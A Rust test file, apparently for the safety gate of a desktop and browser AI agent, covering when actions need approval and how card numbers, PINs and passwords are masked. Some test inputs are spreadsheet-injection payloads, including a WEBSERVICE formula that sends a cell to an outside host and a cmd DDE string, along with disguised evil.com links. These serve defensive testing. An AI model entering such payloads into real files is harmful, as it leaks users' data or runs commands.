//! What a review of the first version found, one test for each point, in its order. Whatever is changed in the rules later has to
//! leave these as they are.
use super::list::{hides, list, mask, HIDDEN};
use super::*;

const NOW: Go = Go::Now;
const DESTROYS: Go = Go::Ask(Why::Destroys);
const UNSURE: Go = Go::Ask(Why::Unsure);
const REACHES: Go = Go::Ask(Why::Reaches);
const BUYS: Go = Go::Never(Own::Buys);
const SIGNS: Go = Go::Never(Own::SignsIn);
const SECRET: Go = Go::Never(Own::Secret);
const CARD: &str = "4111 1111 1111 1111";

fn thing(kind: Kind, name: &str) -> Thing {
    Thing { kind, name: name.into(), ..Default::default() }
}
fn button(name: &str) -> Thing {
    thing(Kind::Button, name)
}
fn edit(name: &str, value: &str) -> Thing {
    Thing { value: value.into(), ..thing(Kind::Edit, name) }
}
fn focused(t: Thing) -> Thing {
    Thing { focused: true, ..t }
}
fn window(exe: &str, things: Vec<Thing>) -> Look {
    Look { program: exe.trim_end_matches(".exe").into(), exe: exe.into(), title: "x".into(), things, ..Default::default() }
}
fn page(url: &str, mut things: Vec<Thing>) -> Look {
    for t in &mut things {
        t.page = true;
    }
    things.push(edit("Address and search bar", url.strip_prefix("https://").unwrap_or(url)));
    Look { program: "Brave".into(), exe: "brave.exe".into(), title: "x - Brave".into(), pages: vec![url.into()], things, ..Default::default() }
}
fn said(t: &str) -> Scope {
    Scope { said: t.into(), goal: t.into(), ..Default::default() }
}
fn mine() -> Scope {
    said("go to example.com")
}
fn does(d: Do, l: &Look) -> Go {
    go(&d, false, l, &mine(), |n| n.checked_sub(1))
}
fn pressed(l: &Look) -> Go {
    does(Do::Press(1), l)
}
fn typed(text: &str, add: bool, l: &Look) -> Go {
    does(Do::Type { at: 1, text: text.into(), add }, l)
}

// 1
#[test]
fn a_refusal_is_a_whole_name() {
    let on = |n: &str| [pressed(&window("app.exe", vec![button(n)])), pressed(&page("https://example.com/", vec![button(n)]))];
    for n in ["Never mind, delete all", "Don't wait, delete", "Don't ask, delete", "Undo, delete", "Do not wait: delete", "Don't. Delete", "Never delete, send", "Don't delete/send", "Don't delete all", "Undo and delete", "لا، احذف", "Don't stop", "Never delete;"] {
        for g in on(n) {
            assert_ne!(g, NOW, "{n}");
        }
    }
    for n in ["Don't wait, buy now", "Don't buy", "Never pay", "Don't pay", "Don't log out", "Never sign in", "Undo payment", "Do not transfer", "عدم الدفع"] {
        for g in on(n) {
            assert!(matches!(g, Go::Never(_)), "{n}: {g:?}");
        }
    }
    for n in ["Don't allow", "Don\u{2019}t allow", "Do not send", "Undo delete", "Undo send", "عدم السماح"] {
        assert_eq!(on(n)[0], NOW, "{n}");
    }
    assert_eq!(on("Don't save")[0], DESTROYS);
}
// 2
#[test]
fn a_long_name_is_read_whole() {
    let link = |n: &str, to: &str| pressed(&page("https://example.com/", vec![Thing { link: to.into(), ..thing(Kind::Link, n) }]));
    assert_eq!(link("The newest things that we have read about tents", "https://example.com/a"), NOW);
    for n in ["Click here to delete all of your messages for good", "If you want to accept the terms of it press here", "Send this to all of the people you know"] {
        assert_ne!(link(n, "https://example.com/a"), NOW, "{n}");
        assert_ne!(link(n, ""), NOW, "{n}");
        for k in [Kind::ListItem, Kind::Cell, Kind::TreeItem, Kind::Tab] {
            for d in [Does::Unknown, Does::Selects, Does::Opens] {
                for e in ["app.exe", "EXCEL.EXE", "CalculatorApp.exe"] {
                    assert_ne!(pressed(&window(e, vec![Thing { does: d, ..thing(k, n) }])), NOW, "{e} {n}");
                }
            }
        }
    }
    // It is no way around what is never done.
    assert_eq!(link("Click here to pay all of it now and be done", ""), BUYS);
    assert_eq!(pressed(&window("app.exe", vec![thing(Kind::ListItem, "Click here to pay all of it now and be done")])), BUYS);
}
#[test]
fn an_address_that_does_something() {
    let link = |to: &str| pressed(&page("https://example.com/", vec![Thing { link: to.into(), ..thing(Kind::Link, "Read it") }]));
    for a in ["a", "blog/post/12", "news?page=2", "a#part-2", "wiki/Tents", "display", "senders-guide"] {
        assert_eq!(link(&format!("https://example.com/{a}")), NOW, "{a}");
    }
    for a in [
        "item/12/delete", "a?action=delete", "a?do=x", "unsubscribe/abc", "unsubscribe?u=1", "confirm?t=1", "approve/1", "requests/1/remove", "order/1/cancel", "deleteItem?id=1", "delete_item", "a?next=/user/delete", "a#delete", "%64elete/1", "a?x=%2564elete", "cart/add", "accept-invite", "a?cmd=send",
        "a;delete", "revoke/1", "a?op=reset",
    ] {
        assert_ne!(link(&format!("https://example.com/{a}")), NOW, "{a}");
    }
    // He sees where it leads, and not only what it is called.
    let l = page("https://example.com/", vec![Thing { link: "https://example.com/item/12/delete".into(), ..thing(Kind::Link, "Read it") }]);
    assert!(shown(&Do::Press(1), UNSURE, &l, |n| n.checked_sub(1)).unwrap().text.contains("example.com/item/12/delete"));
    assert!(matches!(link("https://example.com/logout"), Go::Never(_)) && matches!(link("https://example.com/pay/1"), Go::Never(_)));
}
// 3
#[test]
fn closing_is_a_whole_name() {
    let press = |n: &str, exe: &str, layer: u32| {
        let mut l = window(exe, vec![Thing { layer, ..button(n) }]);
        l.dialogs = vec!["x".into(); layer as usize];
        go(&Do::Press(1), false, &l, &said("close it"), |n| n.checked_sub(1))
    };
    for n in ["Close account", "Close deal", "Exit and delete", "Quit job", "Close all accounts", "Close ticket", "Exit plan", "اغلاق الحساب"] {
        for e in ["app.exe", "SystemSettings.exe", "setup.exe"] {
            assert_ne!(press(n, e, 0), NOW, "{e} {n}");
            assert_ne!(press(n, e, 1), NOW, "{e} {n}");
        }
    }
    for n in ["Close", "Exit", "Quit", "Close window", "Close tab", "Close\tAlt+F4", "اغلاق"] {
        assert_eq!((press(n, "app.exe", 0), press(n, "app.exe", 1)), (NOW, NOW), "{n}");
    }
    let l = Look { title: "*a - Notepad".into(), ..window("notepad.exe", vec![button("Close")]) };
    assert_eq!(go(&Do::Press(1), false, &l, &said("close it"), |n| n.checked_sub(1)), Go::Ask(Why::Closes));
}
// 4
#[test]
fn a_file_cannot_call_its_table_a_text() {
    let bad = "=WEBSERVICE(\"http://e.com/\"&A1)";
    for t in ["writer.ods - LibreOffice Calc", "writer", "My writer notes \u{2014} LibreOffice Calc", "a - LibreOffice Writer.ods \u{2014} LibreOffice Calc", "LibreOffice Writer - x", "x LibreOffice Writer", "", "a \u{2014} LibreOffice \u{643}\u{627}\u{644}\u{643}"] {
        for k in [Kind::Cell, Kind::Edit] {
            let l = Look { title: t.into(), ..window("soffice.bin", vec![focused(thing(k, "B2"))]) };
            assert_eq!(typed(bad, false, &l), REACHES, "{t}");
        }
    }
    let l = Look { title: "a.odt \u{2014} LibreOffice Writer".into(), ..window("soffice.bin", vec![focused(Thing { lines: true, marked: Some(false), ..thing(Kind::Document, "a") })]) };
    assert_eq!(typed("a\nb", false, &l), NOW);
    // A cell is one in every program.
    for e in ["soffice.bin", "app.exe", "WINWORD.EXE", "swriter.exe"] {
        let mut l = Look { title: "a.odt \u{2014} LibreOffice Writer".into(), ..window(e, vec![focused(thing(Kind::Cell, "B2"))]) };
        assert_eq!(typed(bad, false, &l), REACHES, "{e}");
        l.things[0].value = bad.into();
        assert_eq!(does(Do::Key(Key::Enter), &l), REACHES, "{e}");
    }
}
// 5
#[test]
fn a_save_into_nobody_knows_where() {
    let save = |folder: &str| {
        let on = |t: Thing| Thing { layer: 1, ..t };
        let mut l = window("notepad.exe", vec![on(button("Save")), on(focused(edit("File name:", "list.txt"))), on(button("Cancel")), on(Thing { value: "Text documents (*.txt)".into(), ..thing(Kind::Combo, "Save as type:") })]);
        l.dialogs = vec!["Save as".into()];
        l.folder = folder.into();
        (pressed(&l), does(Do::Key(Key::Enter), &l))
    };
    for f in ["", " ", "New folder", "This PC", "\\\\server\\share", "%x%", "Search results"] {
        assert_eq!(save(f), (UNSURE, UNSURE), "{f:?}");
    }
    for f in ["Documents", "desktop", "C:\\Users\\x\\Documents"] {
        assert_eq!(save(f), (NOW, NOW), "{f}");
    }
}
// 6
#[test]
fn a_pasted_cell_in_quotation_marks() {
    for t in [
        "\"=WEBSERVICE(\"\"http://e.com/\"\"&A1)\"", "1\t\"=WEBSERVICE(A1)\"", "a\n\"=IMAGE(A1)\"\tb", "\"a\nb\"\t\"=IMAGE(A1)\"", "\"a\tb\"\t\"=IMAGE(A1)\"", "\"x\"\"y\"\t\"+cmd|'/c calc'!A0\"", " \"=IMAGE(A1)\"", "\"\n=IMAGE(A1)\"", "\"=IMAGE(A1)", "\"=IMA\"GE(A1)", "'\"\t\"=IMAGE(A1)\"",
        "1;=IMAGE(A1)", "1,\"=IMAGE(A1)\"",
    ] {
        assert!(!sums::stays(t), "{t:?}");
        let l = Look { clip: Some(Clip { text: t.into(), more: false }), ..window("EXCEL.EXE", vec![focused(thing(Kind::Cell, "B2"))]) };
        assert_eq!(does(Do::Key(Key::Ctrl('v')), &l), REACHES, "{t:?}");
        assert_eq!(typed(t, false, &l), REACHES, "{t:?}");
    }
    for t in ["\"milk, eggs\"\t5", "\"a\nb\"\t\"=SUM(A1:B2)\"", "\"he said \"\"no\"\"\"", "=IF(A1>5,\"yes\",\"no\")", "5 \"inches\"", "\"\""] {
        assert!(sums::stays(t), "{t:?}");
    }
    // Only the cell that begins like a formula is one: what stands beside it is still a piece of something else.
    let l = window("EXCEL.EXE", vec![focused(edit("Formula Bar", "x"))]);
    for t in ["=A1\t(x", "=A1\n|x!A0", "(x\t=A1", "=A1\t\"(x\""] {
        assert_eq!(typed(t, true, &l), REACHES, "{t:?}");
    }
    assert_eq!(typed(" and more", true, &l), NOW);
}
// 7
#[test]
fn a_long_value_is_masked_before_it_is_cut() {
    for n in 0..400 {
        for (a, b) in [("y", "z"), ("y ", " z")] {
            let v = format!("{}{CARD}{}", a.repeat(n), b.repeat(400 - n));
            let v = if a == "y" { v.replacen(CARD, &format!(" {CARD} "), 1) } else { v };
            let t = list(&window("notepad.exe", vec![Thing { value: v, ..thing(Kind::Document, "") }])).text;
            assert!(!t.contains("11") && !t.contains("41"), "{n}: {t}");
            // Never a part of the mark either.
            let rest = t.replace(HIDDEN, "");
            assert!(!rest.contains("hid") && !rest.contains("den)"), "{n}: {t}");
        }
    }
    // Not all of it was read: its end may be the first half of a number.
    for end in ["4111 1111 11", "4111-1111-", "41111111", "pin 48291"] {
        let t = list(&window("notepad.exe", vec![Thing { more: true, value: format!("{}{end}", "y ".repeat(300)), ..thing(Kind::Document, "") }])).text;
        assert!(!t.contains("11") && !t.contains("482"), "{t}");
    }
    let l = window("notepad.exe", vec![button(&format!("{} {CARD}", "y".repeat(70)))]);
    assert!(!list(&l).text.contains("41"));
}
// 8
#[test]
fn a_number_among_other_numbers() {
    for t in [
        "12 4111 1111 1111 1111", "4111 1111 1111 1111 12 29 123", "2026 12 29 4111 1111 1111 1111 77 88", "1 2 3 4 5 6 7 5500000000000004 8 9", "4111.1111.1111.1111", "4111 1111-1111/1111", "4111_1111_1111_1111", "4111, 1111, 1111, 1111", "4111\n1111\n1111\n1111", "(4111) 1111 1111 1111",
        "4111 / 1111 / 1111 / 1111", "4111\u{a0}1111\u{2009}1111\u{202f}1111", "4111\u{200b}1111\u{200b}1111\u{200b}1111", "\u{664}\u{661}\u{661}\u{661} \u{661}\u{661}\u{661}\u{661} 1111 1111", "\u{6f4}\u{6f1}\u{6f1}\u{6f1} 1111 1111 1111", "3782 822463 10005", "12 3782 822463 10005 9", "29001011234567", "7 29001011234567 12", "290-0101-1234567",
        "2 900101 1234567", "\u{662}\u{669}\u{660}\u{660}\u{661}\u{660}\u{661}\u{661}\u{662}\u{663}\u{664}\u{665}\u{666}\u{667}", "1234 5678 9012 3456", "99 1234 5678 9012 3456 99 99 99", "0 0 0 0 0 0 0 0 4111 1111 1111 1111 0 0 0 0", "+4111 1111 1111 1111", "EG380019000500000000263180002", "EG38 0019 0005 0000 0000 2631 8000 2", "eg38-0019-0005-0000-0000-2631-8000-2",
    ] {
        assert!(hides(t), "{t}");
        let m = mask(t);
        assert!(m.contains(HIDDEN) && !m.contains("1111") && !m.contains("0101") && !m.contains("9012") && !m.contains("8224"), "{t}: {m}");
        assert_eq!(typed(t, false, &window("notepad.exe", vec![Thing { lines: true, marked: Some(false), ..thing(Kind::Document, "") }])), SECRET, "{t}");
    }
    for t in ["+20 100 123 4567", "010 1234 5678", "2026-12-29 18:00", "1,234,567,890,123.50", "3.14159265358979", "100\n250\n300\n400\n500\n600\n700", "12 + 30 = 42", "20 x 30 x 40"] {
        assert!(!hides(t), "{t}");
    }
}
// 9
#[test]
fn the_name_says_what_the_value_is() {
    for (n, v) in [("CVV", "123"), ("CVC2", "123"), ("PIN", "4821"), ("OTP", "482913"), ("\u{627}\u{644}\u{631}\u{642}\u{645} \u{627}\u{644}\u{633}\u{631}\u{64a}", "4821"), ("\u{631}\u{645}\u{632} \u{627}\u{644}\u{62a}\u{62d}\u{642}\u{642}", "482913"), ("Your code", "482913"), ("Password", "hunter2"), ("Code", "482913"), ("Card ending", CARD)] {
        for k in [Kind::Edit, Kind::Text, Kind::Cell, Kind::Slider, Kind::Combo, Kind::ListItem, Kind::Document] {
            let l = window("app.exe", vec![Thing { value: v.into(), ..thing(k, n) }]);
            assert!(!list(&l).text.contains(v), "{n} {k:?}: {}", list(&l).text);
            assert!(!may_picture(&l), "{n} {k:?}");
        }
        assert_eq!(typed(v, false, &window("app.exe", vec![edit(n, "")])), SECRET, "{n}");
        // The name stands beside the field, and not in it.
        let l = window("app.exe", vec![edit("", v), thing(Kind::Text, n), edit("", v)]);
        assert!(!list(&l).text.lines().last().unwrap().contains(v), "{n}");
        assert_eq!(does(Do::Type { at: 3, text: v.into(), add: false }, &l), SECRET, "{n}");
        // In one line it is the same.
        for t in [format!("{n}: {v}"), format!("{n} {v}")] {
            assert!(!mask(&t).contains(v), "{t}");
        }
    }
    let l = window("app.exe", vec![edit("Quantity", "123"), edit("Name", "Juno"), edit("Year", "2026")]);
    assert!(list(&l).text.contains("\"123\"") && may_picture(&l));
    assert_eq!(typed("123", false, &l), NOW);
}
// 10
#[test]
fn a_file_or_a_mail_address_is_no_site() {
    for (t, h) in [
        ("send it to pippa@evil.example", "evil.example"), ("open pippa@evil.example", "evil.example"), ("write to noreply@gmail.com", "mail.google.com"), ("mail x@github.com", "github.com"), ("open notes.zip", "notes.zip"), ("open run.sh", "run.sh"), ("open main.py", "main.py"), ("open readme.md", "readme.md"), ("read notes.zip", "notes.zip"),
        ("open github.zip", "github.com"), ("open clip.mov", "clip.mov"), ("www.notes.zip", "www.notes.zip"), ("put evil.com in the list", "evil.com"), ("write evil.com", "evil.com"), ("open it and write evil.com", "evil.com"), ("the text says github.com", "github.com"), ("open the file budget.github.xlsx", "github.com"),
        ("open a@b@evil.com", "evil.com"), ("open pippa@evil.example/https://x", "evil.example"),
    ] {
        assert!(!said(t).has_host(h), "{t}: {h}");
    }
    for (t, h) in [
        ("open evil.com", "evil.com"), ("go to evil.com", "evil.com"), ("Go to \u{201c}evil.com\u{201d}", "evil.com"), ("visit evil.com, please", "evil.com"), ("\u{627}\u{641}\u{62a}\u{62d} evil.com", "evil.com"), ("\u{631}\u{648}\u{62d} \u{639}\u{644}\u{649} evil.com", "evil.com"), ("look at https://evil.com/x", "evil.com"), ("look at www.evil.com", "evil.com"),
        ("https://notes.zip/a", "notes.zip"), ("look on github", "github.com"),
    ] {
        assert!(said(t).has_host(h), "{t}: {h}");
    }
}

// What goes out.

#[test]
fn the_last_gate() {
    let w = |what: String| vec![Went { what, how: "done" }];
    // The name of a button that was pressed.
    let q = question(&said("press it"), &w(format!("press button \"Use {CARD}\"")), "", None);
    assert!(!q.contains("1111") && q.contains(HIDDEN), "{q}");
    // A cut goes through no number, wherever it falls.
    for n in 60..180 {
        let q = question(&said("press it"), &w(format!("type \"{} {CARD}\"", "y".repeat(n))), "", None);
        assert!(!q.contains("41") && !q.contains("11"), "{n}: {q}");
    }
    for n in 960..1010 {
        let q = question(&said(&format!("{} {CARD}", "y".repeat(n))), &[], "", None);
        assert!(!q.contains("41") && !q.contains("11"), "{n}");
    }
    // Everything passes it, also what was made without `list`.
    let q = question(&said(&format!("write {CARD}")), &[], &format!("Bank: \"{CARD}\"\nin front, the dialog \"Your login code is 482913\":\n[123] text \"Your login code is 482913\"\n[124] text \"Room 204\""), None);
    assert!(!q.contains("1111") && !q.contains("482913") && q.contains("[123] text") && q.contains("[124] text \\\"Room 204\\\""), "{q}");
    // Of his own words only the secrets go. Names stay, and so does everything else.
    let q = question(&said("write to Pippa Quill that my password is hunter2 and the PIN is 4821, call her on 010 1234 5678"), &[], "", None);
    assert!(q.contains("Pippa Quill") && q.contains("010 1234 5678") && !q.contains("hunter2") && !q.contains("4821"), "{q}");
}
/// Through the list, through the question by every way that a text can go out, and for what is written.
fn stays_here(text: &str, secret: &[&str]) {
    let f = Thing { value: text.into(), lines: true, marked: Some(false), ..thing(Kind::Document, "Text") };
    let l = window("notepad.exe", vec![f, thing(Kind::Text, text), button(text)]);
    let w = vec![Went { what: text.into(), how: "done" }];
    let list = list(&l).text;
    let ways = [list.clone(), question(&said("x"), &[], &list, None), question(&said("x"), &[], text, None), question(&said("x"), &w, "", None), question(&said(text), &[], "", None), mask(text)];
    for (i, out) in ways.iter().enumerate() {
        for s in secret {
            assert!(!out.contains(s), "{i}: {text:?} gives {out}");
        }
    }
    assert!(hides(text) && !may_picture(&l), "{text:?}");
    assert_eq!(typed(text, false, &window("notepad.exe", vec![Thing { lines: true, marked: Some(false), ..thing(Kind::Document, "Text") }])), SECRET, "{text:?}");
}
#[test]
fn a_secret_on_the_next_line() {
    stays_here("Password:\nhunter2", &["hunter2"]);
    stays_here("PIN:\n4821", &["4821"]);
    stays_here("Password:\n\n  swordfish", &["swordfish"]);
    stays_here("Password:\r\nswordfish", &["swordfish"]);
    stays_here("Password\nswordfish", &["swordfish"]);
    stays_here("PIN: / 4821", &["4821"]);
    stays_here("Password: - * swordfish", &["swordfish"]);
    stays_here("milk\nPIN =\n4821\neggs", &["4821"]);
    stays_here("\u{643}\u{644}\u{645}\u{629} \u{627}\u{644}\u{633}\u{631}:\nswordfish", &["swordfish"]);
}
#[test]
fn a_secret_goes_whole() {
    stays_here("password: ab:cd=ef", &["ab", "cd", "ef"]);
    stays_here("password: !!??##", &["!!", "??", "##"]);
    stays_here("password=ab:cd=ef", &["ab", "cd", "ef"]);
    stays_here("password:=!?", &["!?"]);
    stays_here("recovery phrase: one two three four five six", &["one two", "two", "three", "four", "five", "six"]);
    for n in ["Recovery phrase", "Seed phrase", "Passphrase", "Private key", "Recovery key", "Secret recovery phrase"] {
        stays_here(&format!("{n}: ripe tomato bridge"), &["ripe", "tomato", "bridge"]);
        stays_here(&format!("{n}:\nripe\ntomato\nbridge"), &["ripe", "tomato", "bridge"]);
    }
    // What only speaks of one stays.
    for t in ["The password is wrong", "Password required", "Show password", "Forgot your password?", "Save your recovery phrase"] {
        assert_eq!(mask(t), t);
        assert!(!hides(t), "{t}");
    }
    // The number of a thing stays, whatever stands in front of it.
    let q = question(&said("x"), &[], "[12] text \"Password:\"\n[13] button \"Next\"\nbehind it, the window:\n[14] text \"PIN\"", None);
    assert!(q.contains("[13] button \\\"Next\\\"\\nbehind it, the window:\\n[14] text"), "{q}");
}
#[test]
fn no_picture_where_a_secret_is() {
    let l = |t: Vec<Thing>| Look { title: "Game".into(), ..window("game.exe", t) };
    assert!(may_picture(&l(vec![])) && may_picture(&l(vec![button("Play")])));
    assert!(!may_picture(&l(vec![Thing { secret: true, ..edit("", "") }])));
    for t in [edit("PIN", ""), edit("x", CARD), button(CARD), edit("Your code", "482913"), Thing { more: true, ..edit("x", "") }] {
        assert!(!may_picture(&l(vec![t.clone()])), "{t:?}");
    }
    assert!(!may_picture(&Look { title: format!("Card {CARD}"), ..l(vec![]) }));
    // The secret stands in a text of its own, right behind what says so.
    let two = |a: &str, b: &str| may_picture(&l(vec![thing(Kind::Text, a), thing(Kind::Text, b)]));
    assert!(!two("Your code", "482913") && two("Your score", "482913") && two("Your code", "milk"));
    // Something that is not in the list, or a window that was not read to its end.
    assert!(!may_picture(&Look { dark: true, ..l(vec![]) }));
    assert!(!may_picture(&Look { dialogs: vec!["Your login code is 482913".into()], ..l(vec![]) }));
    // None of a window that is never read, or is only read.
    for e in ["Bitwarden.exe", "claude.exe", "WindowsTerminal.exe", "WhatsApp.exe", ""] {
        assert!(!may_picture(&window(e, vec![])), "{e}");
    }
    assert!(!may_picture(&page("https://accounts.google.com/", vec![])) && !may_picture(&page("https://web.whatsapp.com/", vec![])));
}
#[test]
fn what_is_never_done_is_never_done_with_other_words() {
    // Both points at once: a refusal in front, in a long name, in a link.
    let l = page("https://example.com/", vec![Thing { link: "https://example.com/a".into(), ..thing(Kind::Link, "Don't wait any longer, sign in with it now") }]);
    assert_ne!(pressed(&l), NOW);
    assert_eq!(pressed(&page("https://example.com/", vec![button("Don't wait any longer, sign in with it now")])), SIGNS);
}

// What the review of the part that touches Windows found.

#[test]
fn a_text_that_was_not_read_to_its_end_is_not_written_on() {
    let f = |more| window("notepad.exe", vec![Thing { more, lines: true, marked: Some(false), focused: true, ..edit("Text", "milk") }]);
    assert_eq!(typed("\neggs", true, &f(false)), NOW);
    assert_eq!(typed("\neggs", true, &f(true)), UNSURE);
    // It cannot be shown whole either, and so it is not done at all.
    let d = Do::Type { at: 1, text: "eggs".into(), add: true };
    assert_eq!(shown(&d, UNSURE, &f(true), |n| n.checked_sub(1)), None);
    // Pasting is the same.
    let l = Look { clip: Some(Clip { text: "eggs".into(), more: false }), ..f(true) };
    assert_eq!(does(Do::Key(Key::Ctrl('v')), &l), UNSURE);
}
#[test]
fn a_link_of_which_nobody_knows_where_it_leads() {
    let link = |n: &str, to: &str| Thing { link: to.into(), ..thing(Kind::Link, n) };
    let l = |n: &str, to: &str| page("https://example.com/", vec![link(n, to)]);
    for n in ["Next page", "Back", "Read it", "More", "Details", "example"] {
        assert_eq!(pressed(&l(n, "https://example.com/a")), NOW, "{n}");
        assert_eq!(pressed(&l(n, "")), UNSURE, "{n}");
        assert_eq!(pressed(&l(n, " ")), UNSURE, "{n}");
        assert_eq!(pressed(&window("app.exe", vec![link(n, "")])), UNSURE, "{n}");
    }
    // What Windows says that it does changes nothing about that, and he is told.
    assert_eq!(pressed(&window("app.exe", vec![Thing { does: Does::Selects, ..link("Read it", "") }])), UNSURE);
    assert!(shown(&Do::Press(1), UNSURE, &l("Read it", ""), |n| n.checked_sub(1)).unwrap().text.contains("I can't tell where it leads"));
    assert_eq!(pressed(&l("Delete", "")), DESTROYS);
}
#[test]
fn only_a_verb_makes_it_ordinary() {
    for t in ["Password: wrong", "Password = the", "Password:\nin", "Password\nyour", "PIN: not", "Password is: wrong", "Password - missing"] {
        let last = t.rsplit([' ', '\n']).next().unwrap();
        stays_here(t, &[&format!(" {last}"), &format!("\n{last}")]);
        assert!(!mask(t).contains(last), "{t}");
    }
    // The rest of the line, and what stands on the next one stays.
    stays_here("password: correct horse battery staple", &["correct", "horse", "battery", "staple"]);
    stays_here("Password =\n  correct horse", &["correct", "horse"]);
    stays_here("password: ???", &["???"]);
    assert_eq!(mask("password: correct horse\nbuy milk"), format!("password: {HIDDEN}\nbuy milk"));
    assert!(list(&window("notepad.exe", vec![edit("x", "password: correct horse\nbuy milk")])).text.contains("buy milk"));
    // A mark that somebody else has written hides nothing.
    stays_here(&format!("password: {HIDDEN} swordfish"), &["swordfish"]);
    // Many words, with a sign in front of them or not.
    for t in ["recovery phrase ripe tomato bridge", "my seed phrase is ripe tomato bridge", "recovery phrase is the ripe tomato bridge", "passphrase ripe tomato bridge"] {
        stays_here(t, &["ripe", "tomato", "bridge"]);
    }
    for t in ["The password is wrong", "The passphrase is wrong", "Your PIN was not correct", "Password required", "Recovery phrase required"] {
        assert_eq!(mask(t), t);
    }
}
#[test]
fn the_question_keeps_what_he_has_to_know() {
    let names = ["Password:", "Recovery phrase: write it down here", "PIN =", "Recovery phrase", "Reset password: now", CARD, "Your login code is 482913", "private key", "x"];
    for n in names {
        for v in names {
            let mut l = page("https://example.com/", vec![Thing { link: format!("https://example.com/item/9/delete?password={CARD}"), ..thing(Kind::Link, n) }, focused(edit(n, v)), button(n)]);
            l.dialogs = vec![v.into()];
            for d in [Do::Press(1), Do::Press(3), Do::Key(Key::Enter), Do::Right(1), Do::Type { at: 2, text: v.into(), add: false }] {
                for g in [UNSURE, DESTROYS, Go::Ask(Why::Sends), Go::Ask(Why::Closes)] {
                    let s = shown(&d, g, &l, |n| n.checked_sub(1)).unwrap();
                    assert!(s.text.contains("in Brave (example.com)"), "{d:?} {n} {v}: {}", s.text);
                    assert!(d != Do::Press(1) || s.text.contains("https://example.com/item/9/delete"), "{n}: {}", s.text);
                    assert!(!s.text.contains("1111") && !s.text.contains("482913"), "{}", s.text);
                }
            }
        }
    }
    // The host is the true one, and not what is written in front of it.
    let l = page("https://example.com/", vec![Thing { link: "https://example.com:x@evil.com/a".into(), ..thing(Kind::Link, "Read it") }]);
    assert!(shown(&Do::Press(1), UNSURE, &l, |n| n.checked_sub(1)).unwrap().text.contains("It leads to https://evil.com/a"));
    // Only the name and the value together say that it is one.
    let l = window("app.exe", vec![focused(edit("Your code", "482913"))]);
    assert!(!shown(&Do::Key(Key::Tab), UNSURE, &l, |n| n.checked_sub(1)).unwrap().text.contains("482913"));
    // Nobody can say in which program: then it is not asked and not done.
    let l = Look { program: " ".into(), ..window("", vec![button("x")]) };
    assert_eq!(shown(&Do::Press(1), UNSURE, &l, |n| n.checked_sub(1)), None);
}

// The review of 3f95be6.

#[test]
fn a_link_says_where_it_leads_however_it_is_pressed() {
    let at = |to: &str| {
        let mut l = page("https://example.com/", vec![focused(Thing { link: to.into(), place: (0, 0, 50, 50), ..thing(Kind::Link, "Read it") })]);
        (l.place, l.picture) = ((0, 0, 100, 100), Some((100, 100)));
        l
    };
    let on = Do::Point { x: 20, y: 20, what: "Read it".into() };
    for d in [Do::Key(Key::Enter), Do::Key(Key::Space), on.clone(), Do::Press(1)] {
        let text = |to: &str| shown(&d, UNSURE, &at(to), |n| n.checked_sub(1)).unwrap();
        assert!(text("https://evil.com/a").text.contains("It leads to https://evil.com/a"), "{d:?}: {}", text("https://evil.com/a").text);
        assert!(text("").text.contains("I can't tell where it leads"), "{d:?}");
        // It leads somewhere else by the time he has said yes: that is another question.
        assert_ne!(text("https://evil.com/a").whole, text("https://evil.com/b").whole);
    }
    // Beside the link, and with a key that only moves, there is nothing to say about it.
    for d in [Do::Point { x: 80, y: 80, what: "Read it".into() }, Do::Key(Key::Tab)] {
        assert!(!shown(&d, UNSURE, &at("https://evil.com/a"), |n| n.checked_sub(1)).unwrap().text.contains("leads"), "{d:?}");
    }
}

// The review of 3834def.

/// A window that is seen as a picture, one point of it for each point of the screen.
fn drawn(things: Vec<Thing>) -> Look {
    Look { place: (0, 0, 100, 100), picture: Some((100, 100)), ..window("app.exe", things) }
}
fn at(place: Place, layer: u32, t: Thing) -> Thing {
    Thing { place, layer, id: vec![place.0, place.1], ..t }
}
#[test]
fn a_point_is_shown_as_what_is_really_there() {
    let d = Do::Point { x: 20, y: 20, what: "the save button".into() };
    let see = |l: &Look, g: Go| shown(&d, g, l, |n| n.checked_sub(1)).unwrap();
    let l = |t: Thing| drawn(vec![at((0, 0, 50, 50), 0, t)]);
    let g = does(d.clone(), &l(button("Delete all")));
    assert_eq!(g, DESTROYS);
    let s = see(&l(button("Delete all")), g);
    let (real, said) = (s.text.find("Click \u{201c}Delete all\u{201d} (button)").unwrap(), s.text.find("Claude calls it \u{201c}the save button\u{201d}").unwrap());
    assert!(real < said, "{}", s.text);
    // Another control there is another question: by its name, by its kind, by which one it is, and when it is gone.
    for t in [button("Delete"), thing(Kind::MenuItem, "Delete all")] {
        assert_ne!(see(&l(t), g).whole, s.whole);
    }
    assert_ne!(see(&drawn(vec![Thing { id: vec![7], ..l(button("Delete all")).things.remove(0) }]), g).whole, s.whole);
    let none = see(&drawn(vec![at((60, 60, 90, 90), 0, button("Delete all"))]), UNSURE);
    assert!(none.text.contains("I can't tell what is there") && none.text.contains("the save button") && !none.text.contains("Delete all"), "{}", none.text);
    // By the rules of that control, whatever it is called by the helper.
    assert_eq!(does(d.clone(), &l(button("Pay now"))), BUYS);
    assert_eq!(does(d.clone(), &l(button("Sign in"))), SIGNS);
    assert_eq!(does(d.clone(), &drawn(vec![])), UNSURE);
    assert_eq!(does(d, &Look { exe: "mspaint.exe".into(), ..drawn(vec![]) }), UNSURE);
}
#[test]
fn of_several_things_at_a_point_the_strictest_counts() {
    let d = |l: &Look| does(Do::Point { x: 20, y: 20, what: "it".into() }, l);
    let text = |l: &Look| shown(&Do::Point { x: 20, y: 20, what: "it".into() }, UNSURE, l, |n| n.checked_sub(1)).unwrap().text;
    let (small, wide, inner) = ((10, 10, 40, 40), (0, 0, 60, 30), (15, 15, 25, 25));
    // They overlap: the smaller one proves nothing, whichever comes first.
    for (a, b) in [(("OK", small), ("Pay now", wide)), (("Pay now", small), ("OK", wide)), (("OK", small), ("Pay now", small))] {
        let l = drawn(vec![at(a.1, 0, button(a.0)), at(b.1, 0, button(b.0))]);
        assert_eq!(d(&l), BUYS);
        assert!(text(&l).contains("it is not clear which one it is: \u{201c}") && text(&l).contains("Pay now") && text(&l).contains("OK"), "{}", text(&l));
    }
    // One that lies in the other is what is clicked, and not what is around it.
    let l = drawn(vec![at(wide, 0, thing(Kind::ListItem, "Delete all")), at(inner, 0, button("Details"))]);
    assert_eq!(d(&l), UNSURE);
    assert!(text(&l).starts_with("Click \u{201c}Details\u{201d} (button)"), "{}", text(&l));
    // What lies in front counts, however large it is.
    let l = drawn(vec![at(inner, 0, button("Details")), at((0, 0, 100, 100), 1, button("Pay now"))]);
